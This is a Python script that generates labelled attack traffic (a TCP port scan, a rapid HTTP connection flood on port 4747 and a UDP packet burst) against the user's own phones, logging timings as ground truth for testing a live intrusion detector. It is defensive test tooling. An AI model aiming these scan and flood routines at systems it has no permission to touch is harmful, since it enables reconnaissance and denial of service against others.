"""Three mild attacks against the user's own phones, run from this laptop, with precise start/stop times logged as
ground truth for the live detection check. Nothing leaves the home network. Appends to real_device/captures/<name>/attack_log.jsonl.

    python -m real_device.attacks --out real_device/captures/live2/attack_log.jsonl --which scan   --target 192.168.1.14
    python -m real_device.attacks --out real_device/captures/live2/attack_log.jsonl --which flood  --target 192.168.1.14
    python -m real_device.attacks --out real_device/captures/live2/attack_log.jsonl --which udp    --target 192.168.1.14
"""
from __future__ import annotations

import argparse
import json
import socket
import time
from pathlib import Path

COMMON_PORTS = [20, 21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 554, 3389, 4747, 5000, 5353, 8000, 8008,
                8080, 8443, 8888, 9100, 554, 1900, 7000, 62078]


def log(out: Path, **kw) -> None:
    kw["t"] = time.time()
    with open(out, "a") as f:
        f.write(json.dumps(kw) + "\n")


def port_scan(target: str, out: Path, seconds: float = 90.0) -> None:
    """A quick connect-scan of common ports plus a sweep of 1-1024, repeated until `seconds` is up."""
    log(out, attack="scan", target=target, event="start")
    t_end = time.time() + seconds
    ports = COMMON_PORTS + list(range(1, 1025))
    i = 0
    while time.time() < t_end:
        p = ports[i % len(ports)]; i += 1
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.2)
        try:
            s.connect_ex((target, p))
        except OSError:
            pass
        finally:
            s.close()
    log(out, attack="scan", target=target, event="stop", ports_tried=i)


def request_flood(target: str, out: Path, port: int = 4747, seconds: float = 90.0) -> None:
    """Many rapid short-lived connections to the DroidCam port (an application-layer flood, no picture data read)."""
    log(out, attack="flood", target=target, port=port, event="start")
    t_end = time.time() + seconds
    n = 0
    while time.time() < t_end:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.3)
        try:
            s.connect((target, port))
            s.sendall(b"GET / HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
        except OSError:
            pass
        finally:
            s.close()
        n += 1
    log(out, attack="flood", target=target, port=port, event="stop", requests=n)


def udp_burst(target: str, out: Path, seconds: float = 30.0, rate_per_s: int = 200, size: int = 64) -> None:
    """A burst of small UDP packets to random ports, a volumetric packet flood at a modest rate."""
    import random
    log(out, attack="udp", target=target, event="start")
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = b"x" * size
    t_end = time.time() + seconds
    n = 0
    interval = 1.0 / rate_per_s
    while time.time() < t_end:
        try:
            s.sendto(payload, (target, random.randint(1024, 65535)))
        except OSError:
            pass
        n += 1
        time.sleep(interval)
    s.close()
    log(out, attack="udp", target=target, event="stop", packets=n)


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--which", required=True, choices=["scan", "flood", "udp"])
    ap.add_argument("--target", required=True)
    ap.add_argument("--out", required=True)
    ap.add_argument("--seconds", type=float, default=0.0)
    a = ap.parse_args()
    out = Path(a.out)
    out.parent.mkdir(parents=True, exist_ok=True)
    if a.which == "scan":
        port_scan(a.target, out, a.seconds or 90.0)
    elif a.which == "flood":
        request_flood(a.target, out, seconds=a.seconds or 90.0)
    else:
        udp_burst(a.target, out, seconds=a.seconds or 30.0)


if __name__ == "__main__":
    main()
